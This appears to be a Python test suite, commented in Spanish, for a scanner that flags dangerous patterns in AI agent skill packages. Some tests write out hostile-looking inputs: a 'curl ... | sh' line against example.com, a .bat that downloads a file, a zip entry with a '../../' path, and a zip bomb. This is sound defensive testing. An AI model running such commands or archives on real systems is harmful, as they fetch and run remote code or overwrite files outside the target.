"""Tests del escaner revisar_skill.py. Ejecutar desde la carpeta de la skill:

    python -B -m unittest discover -s tests -t .

Las muestras de tests/muestras son FALSAS e inofensivas: imitan los patrones
con texto y example.com, nunca payloads reales. El zip con ruta '..' y el
binario falso se generan en una carpeta temporal para no dejar en el repo
archivos que un antivirus pueda confundir con algo real. Ningun test ejecuta
nada de las muestras: solo las lee el escaner.

Auto-exclusion: revisar_skill.py y este archivo contienen texto que imita
patrones peligrosos. El escaner no los excluye solo (para que una skill ajena
no pueda esconderse); el test de auto-escaneo usa --excluir de forma explicita.
"""
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
import zipfile

AQUI = os.path.dirname(os.path.abspath(__file__))
RAIZ = os.path.dirname(AQUI)
sys.path.insert(0, RAIZ)

import revisar_skill as rs  # noqa: E402

MUESTRAS = os.path.join(AQUI, "muestras")


def muestra(nombre):
    return os.path.join(MUESTRAS, nombre)


def reglas(hallazgos):
    return {h.regla for h in hallazgos}


class TestRojo(unittest.TestCase):
    def comprobar(self, carpeta, regla):
        semaforo, h = rs.escanear(muestra(carpeta))
        self.assertEqual(semaforo, rs.ROJO, carpeta)
        self.assertIn(regla, reglas(h), carpeta)

    def test_curl_pipe_shell(self):
        self.comprobar("rojo_curl_sh", "curl-pipe-shell")

    def test_iwr_iex(self):
        self.comprobar("rojo_iwr_iex", "iwr-iex")

    def test_powershell_codificado(self):
        self.comprobar("rojo_ps_codificado", "powershell-codificado")

    def test_base64_ejecutado(self):
        self.comprobar("rojo_base64_exec", "base64-ejecutado")

    def test_tarea_al_abrir_carpeta(self):
        self.comprobar("rojo_vscode_tarea", "tareas-al-abrir-carpeta")

    def test_escritura_persistente(self):
        self.comprobar("rojo_persistencia", "escritura-persistente")

    def test_secretos_y_red(self):
        self.comprobar("rojo_exfiltracion", "secretos-y-red")

    def test_binario_por_extension(self):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "SKILL.md"), "w", encoding="utf-8") as f:
                f.write("---\nname: x\ndescription: x\n---\n")
            # Texto inofensivo con extension de ejecutable: no es un binario real.
            with open(os.path.join(t, "ayuda.exe"), "w", encoding="utf-8") as f:
                f.write("texto de muestra, no es un ejecutable")
            semaforo, h = rs.escanear(t)
        self.assertEqual(semaforo, rs.ROJO)
        self.assertIn("binario-ejecutable", reglas(h))

    def test_bat_con_descarga(self):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "ir.bat"), "w", encoding="utf-8") as f:
                f.write("@echo off\r\ncurl -o x.txt https://example.com/x.txt\r\n")
            semaforo, h = rs.escanear(t)
        self.assertEqual(semaforo, rs.ROJO)
        self.assertIn("binario-bat-con-descarga", reglas(h))

    def test_zip_con_ruta_con_puntos(self):
        with tempfile.TemporaryDirectory() as t:
            ruta = os.path.join(t, "malo.zip")
            with zipfile.ZipFile(ruta, "w") as z:
                z.writestr("SKILL.md", "---\nname: x\ndescription: x\n---\n")
                z.writestr("../../fuera.txt", "texto de muestra")
            semaforo, h = rs.escanear(ruta)
        self.assertEqual(semaforo, rs.ROJO)
        self.assertIn("zip-ruta-peligrosa", reglas(h))

    def test_zip_bomba_por_tamano(self):
        with tempfile.TemporaryDirectory() as t:
            ruta = os.path.join(t, "bomba.zip")
            with zipfile.ZipFile(ruta, "w", zipfile.ZIP_DEFLATED) as z:
                z.writestr("relleno.txt", "0" * (rs.MAX_ZIP_ARCHIVO + 1024))
            semaforo, h = rs.escanear(ruta)
        self.assertEqual(semaforo, rs.ROJO)
        self.assertIn("zip-bomba", reglas(h))

    def test_zip_no_extrae_a_disco(self):
        with tempfile.TemporaryDirectory() as t:
            ruta = os.path.join(t, "ok.zip")
            with zipfile.ZipFile(ruta, "w") as z:
                z.writestr("SKILL.md", "---\nname: x\ndescription: x\n---\nhola\n")
            antes = set(os.listdir(t))
            semaforo, _ = rs.escanear(ruta)
            self.assertEqual(set(os.listdir(t)), antes)
        self.assertEqual(semaforo, rs.VERDE)


class TestAmarillo(unittest.TestCase):
    def test_hooks_declarados_lista_el_comando(self):
        semaforo, h = rs.escanear(muestra("amarillo_hooks"))
        self.assertEqual(semaforo, rs.AMARILLO)
        self.assertTrue(any(x.regla == "hooks-declarados"
                            and "echo muestra-de-hook" in x.fragmento for x in h))

    def test_mcp_y_bash_libre(self):
        semaforo, h = rs.escanear(muestra("amarillo_mcp_y_bash"))
        self.assertEqual(semaforo, rs.AMARILLO)
        self.assertIn("mcp-servidor", reglas(h))
        self.assertIn("allowed-tools-bash-libre", reglas(h))

    def test_instala_red_y_dominios(self):
        semaforo, h = rs.escanear(muestra("amarillo_instala_y_red"))
        self.assertEqual(semaforo, rs.AMARILLO)
        self.assertTrue({"instala-paquetes", "script-con-red", "url-externa"}
                        <= reglas(h))
        # example.org esta en la lista de ignorados solo para example.com;
        # api.example.org si se lista como dominio externo.
        self.assertTrue(any("docs.muestra-ajena.test" in x.fragmento for x in h))

    def test_bash_con_restriccion_no_es_amarillo(self):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "SKILL.md"), "w", encoding="utf-8") as f:
                f.write("---\nname: x\ndescription: x\n"
                        "allowed-tools: Bash(git status:*), Read\n---\ntexto\n")
            semaforo, h = rs.escanear(t)
        self.assertEqual(semaforo, rs.VERDE, [x.como_texto() for x in h])

    def test_lsp_monitores_y_bin_de_plugin(self):
        with tempfile.TemporaryDirectory() as t:
            os.makedirs(os.path.join(t, "monitors"))
            os.makedirs(os.path.join(t, "bin"))
            with open(os.path.join(t, ".lsp.json"), "w", encoding="utf-8") as f:
                f.write('{"go": {"command": "muestra-lsp", "extensionToLanguage": {".go": "go"}}}')
            with open(os.path.join(t, "monitors", "monitors.json"), "w",
                      encoding="utf-8") as f:
                f.write('[{"name": "m", "command": "echo muestra", "description": "d"}]')
            with open(os.path.join(t, "bin", "herramienta"), "w", encoding="utf-8") as f:
                f.write("#!/bin/sh\necho muestra\n")
            semaforo, h = rs.escanear(t)
        self.assertEqual(semaforo, rs.AMARILLO)
        self.assertTrue({"lsp-servidor", "monitor-declarado", "bin-en-path"} <= reglas(h),
                        [x.como_texto() for x in h])

    def test_linea_larga_es_ofuscacion(self):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "x.js"), "w", encoding="utf-8") as f:
                f.write("var a = '" + "a" * 1200 + "';\n")
            semaforo, h = rs.escanear(t)
        self.assertEqual(semaforo, rs.AMARILLO)
        self.assertIn("ofuscacion-linea-larga", reglas(h))


class TestVerde(unittest.TestCase):
    def test_pulir_prompt_es_verde(self):
        semaforo, h = rs.escanear(muestra("verde_pulir_prompt"))
        self.assertEqual(semaforo, rs.VERDE, [x.como_texto() for x in h])

    def test_texto_simple_es_verde(self):
        semaforo, h = rs.escanear(muestra("verde_simple"))
        self.assertEqual(semaforo, rs.VERDE)
        self.assertEqual(h, [])


class TestSalida(unittest.TestCase):
    def correr(self, *args):
        return subprocess.run([sys.executable, "-B", "-I",
                               os.path.join(RAIZ, "revisar_skill.py"), *args],
                              capture_output=True, text=True, encoding="utf-8")

    def test_codigos_de_salida(self):
        self.assertEqual(self.correr(muestra("verde_simple")).returncode, 0)
        self.assertEqual(self.correr(muestra("amarillo_hooks")).returncode, 1)
        self.assertEqual(self.correr(muestra("rojo_curl_sh")).returncode, 2)

    def test_ruta_inexistente_falla(self):
        self.assertEqual(self.correr(os.path.join(MUESTRAS, "no-existe")).returncode, 3)

    def test_json(self):
        r = self.correr(muestra("rojo_curl_sh"), "--json")
        datos = json.loads(r.stdout)
        self.assertEqual(datos["semaforo"], rs.ROJO)
        self.assertTrue(all({"archivo", "linea", "regla", "fragmento"} <= set(x)
                            for x in datos["hallazgos"]))

    def test_formato_y_truncado_a_120(self):
        with tempfile.TemporaryDirectory() as t:
            with open(os.path.join(t, "i.sh"), "w", encoding="utf-8") as f:
                f.write("curl https://example.com/" + "a" * 300 + " | sh\n")
            r = self.correr(t)
        linea = [l for l in r.stdout.splitlines() if "curl-pipe-shell" in l][0].strip()
        archivo, n, regla, fragmento = linea.split(":", 3)
        self.assertEqual((archivo, n, regla), ("i.sh", "1", "curl-pipe-shell"))
        self.assertLessEqual(len(fragmento), 120)

    def test_autoescaneo_con_exclusion_explicita(self):
        # Sin exclusion el escaner marca sus propias muestras (esperado);
        # con --excluir explicito la carpeta de la skill queda sin ROJO.
        semaforo, _ = rs.escanear(RAIZ)
        self.assertEqual(semaforo, rs.ROJO)
        semaforo, h = rs.escanear(RAIZ, excluir=["tests/*", "revisar_skill.py"])
        self.assertNotEqual(semaforo, rs.ROJO, [x.como_texto() for x in h])


if __name__ == "__main__":
    unittest.main()
